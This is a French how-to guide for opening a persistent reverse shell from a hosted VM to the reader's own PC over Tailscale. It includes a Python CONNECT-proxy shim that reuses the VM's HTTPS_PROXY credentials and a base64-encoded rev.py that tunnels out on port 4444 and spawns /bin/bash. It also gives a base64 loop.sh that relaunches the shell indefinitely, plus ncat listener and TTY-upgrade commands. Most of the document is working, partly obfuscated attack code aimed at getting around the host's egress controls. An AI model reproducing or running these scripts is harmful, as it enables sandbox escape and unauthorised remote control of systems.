# Pré-requis

1. Avoir ce fichier créer a l'instalation et la liasion de Muse et Votre PC via Tailsacle `/home/hatch/workspace/tailscale-ssh/connect-proxy.py`

```python3
#!/usr/bin/env python3
"""HTTP CONNECT proxy shim for ssh ProxyCommand (Tailscale tunnel proxy on port 3130)."""
import os, socket, sys, threading

import base64
from urllib.parse import urlsplit

parts = urlsplit(os.environ.get("HTTPS_PROXY", ""))
phost = parts.hostname
target_host, target_port = sys.argv[1], int(sys.argv[2])

s = socket.create_connection((phost, 3130), timeout=30)
auth = ""
if parts.username:
    creds = f"{parts.username}:{parts.password or ''}".encode()
    auth = f"Proxy-Authorization: Basic {base64.b64encode(creds).decode()}\r\n"
s.sendall(f"CONNECT {target_host}:{target_port} HTTP/1.1\r\nHost: {target_host}:{target_port}\r\n{auth}\r\n".encode())
buf = b""
while b"\r\n\r\n" not in buf:
    chunk = s.recv(4096)
    if not chunk:
        sys.exit(1)
    buf += chunk
if b" 200 " not in buf.split(b"\r\n", 1)[0]:
    sys.exit(1)
rest = buf.split(b"\r\n\r\n", 1)[1]
if rest:
    sys.stdout.buffer.write(rest)
    sys.stdout.buffer.flush()

def pump(src, dst):
    try:
        while True:
            data = src.read1(65536) if hasattr(src, "read1") else src.recv(65536)
            if not data:
                break
            if hasattr(dst, "sendall"):
                dst.sendall(data)
            else:
                dst.write(data)
                dst.flush()
    except Exception:
        pass
    try:
        s.close()
    except Exception:
        pass

t = threading.Thread(target=pump, args=(sys.stdin.buffer, s), daemon=True)
t.start()
pump(s, sys.stdout.buffer)
```

2. Aller dans la section Eve
3. Les commandes sont a ecrire dans la séction "Console VM"

## Créer le dossier et rev.py

Mettre votre ip Tailscale dans le code base64 vous pouvez le faire sur [Cyberchef](https://gchq.github.io/CyberChef/)

```bash
target, port = "IP_TAILSCALE", 4444
```

Code B64 a décoder et remplacer puis réencoder

```bash
aW1wb3J0IG9zLCBzb2NrZXQsIGJhc2U2NCwgcHR5CmZyb20gdXJsbGliLnBhcnNlIGltcG9ydCB1cmxzcGxpdAoKcCA9IHVybHNwbGl0KG9zLmVudmlyb25bIkhUVFBTX1BST1hZIl0pCnMgPSBzb2NrZXQuY3JlYXRlX2Nvbm5lY3Rpb24oKHAuaG9zdG5hbWUsIDMxMzApLCB0aW1lb3V0PTMwKQphdXRoID0gIiIKaWYgcC51c2VybmFtZToKICAgIGNyZWRzID0gZiJ7cC51c2VybmFtZX06e3AucGFzc3dvcmQgb3IgJyd9Ii5lbmNvZGUoKQogICAgYXV0aCA9IGYiUHJveHktQXV0aG9yaXphdGlvbjogQmFzaWMge2Jhc2U2NC5iNjRlbmNvZGUoY3JlZHMpLmRlY29kZSgpfVxyXG4iCnRhcmdldCwgcG9ydCA9ICJWT1RSRV9JUF9UQUlMU0NBTEUiLCA0NDQ0CnMuc2VuZGFsbChmIkNPTk5FQ1Qge3RhcmdldH06e3BvcnR9IEhUVFAvMS4xXHJcbkhvc3Q6IHt0YXJnZXR9Ontwb3J0fVxyXG57YXV0aH1cclxuIi5lbmNvZGUoKSkKYnVmID0gYiIiCndoaWxlIGIiXHJcblxyXG4iIG5vdCBpbiBidWY6CiAgICBjaHVuayA9IHMucmVjdig0MDk2KQogICAgaWYgbm90IGNodW5rOgogICAgICAgIHJhaXNlIFN5c3RlbUV4aXQoMSkKICAgIGJ1ZiArPSBjaHVuawppZiBiIiAyMDAgIiBub3QgaW4gYnVmLnNwbGl0KGIiXHJcbiIsIDEpWzBdOgogICAgcmFpc2UgU3lzdGVtRXhpdCgxKQpzLnNldHRpbWVvdXQoTm9uZSkKZm9yIGZkIGluICgwLCAxLCAyKToKICAgIG9zLmR1cDIocy5maWxlbm8oKSwgZmQpCnB0eS5zcGF3bigiL2Jpbi9iYXNoIikK
```

> Le tout en une seule ligne dans l'app Eve section eve console VM

```bash
mkdir -p /home/hatch/scripts && echo 'VOTRE_SCRIPT_BASE64' | base64 -d > /home/hatch/scripts/rev.py
```

## Créer loop.sh

> Le tout en une seule ligne

Pour l'instant loop ne fonctionne pas trop sur windows mais peut etre sur linux oui

```bash
echo 'IyEvYmluL2Jhc2gKZXhlYyA5Pi90bXAvcmV2LmxvY2sKZmxvY2sgLW4gOSB8fCBleGl0IDAKd2hpbGUgdHJ1ZTsgZG8KICAgIHB5dGhvbjMgL2hvbWUvaGF0Y2gvc2NyaXB0cy9yZXYucHkKICAgIHNsZWVwIDUKZG9uZQo=' | base64 -d > /home/hatch/scripts/loop.sh
```

## Permissions et vérification

```bash
chmod +x /home/hatch/scripts/rev.py /home/hatch/scripts/loop.sh && python3 -m py_compile /home/hatch/scripts/rev.py && cat -n /home/hatch/scripts/loop.sh
```

Vous devez avoir en sortie :

```text
1  #!/bin/bash
2  exec 9>/tmp/rev.lock
3  flock -n 9 || exit 0
4  while true; do
5      python3 /home/hatch/scripts/rev.py
6      sleep 5
7  done
```

## Lancer le script ou le listener

Sur Windows `ncat -lnvp 4444`, puis :

Dans le dossier `home/hatch` de la VM :

```bash
python3 scripts/rev.py 
```

ou

```bash
/home/hatch/scripts/loop.sh
```

## Shell semi-interactif via powershell

```powershell
[Console]::TreatControlCAsInput = $true
ncat -lvnp 4444
```

Puis

```bash
script -qc /bin/bash /dev/null
export TERM=xterm-256color
export SHELL=/bin/bash
stty rows 37 columns 151
clear
```
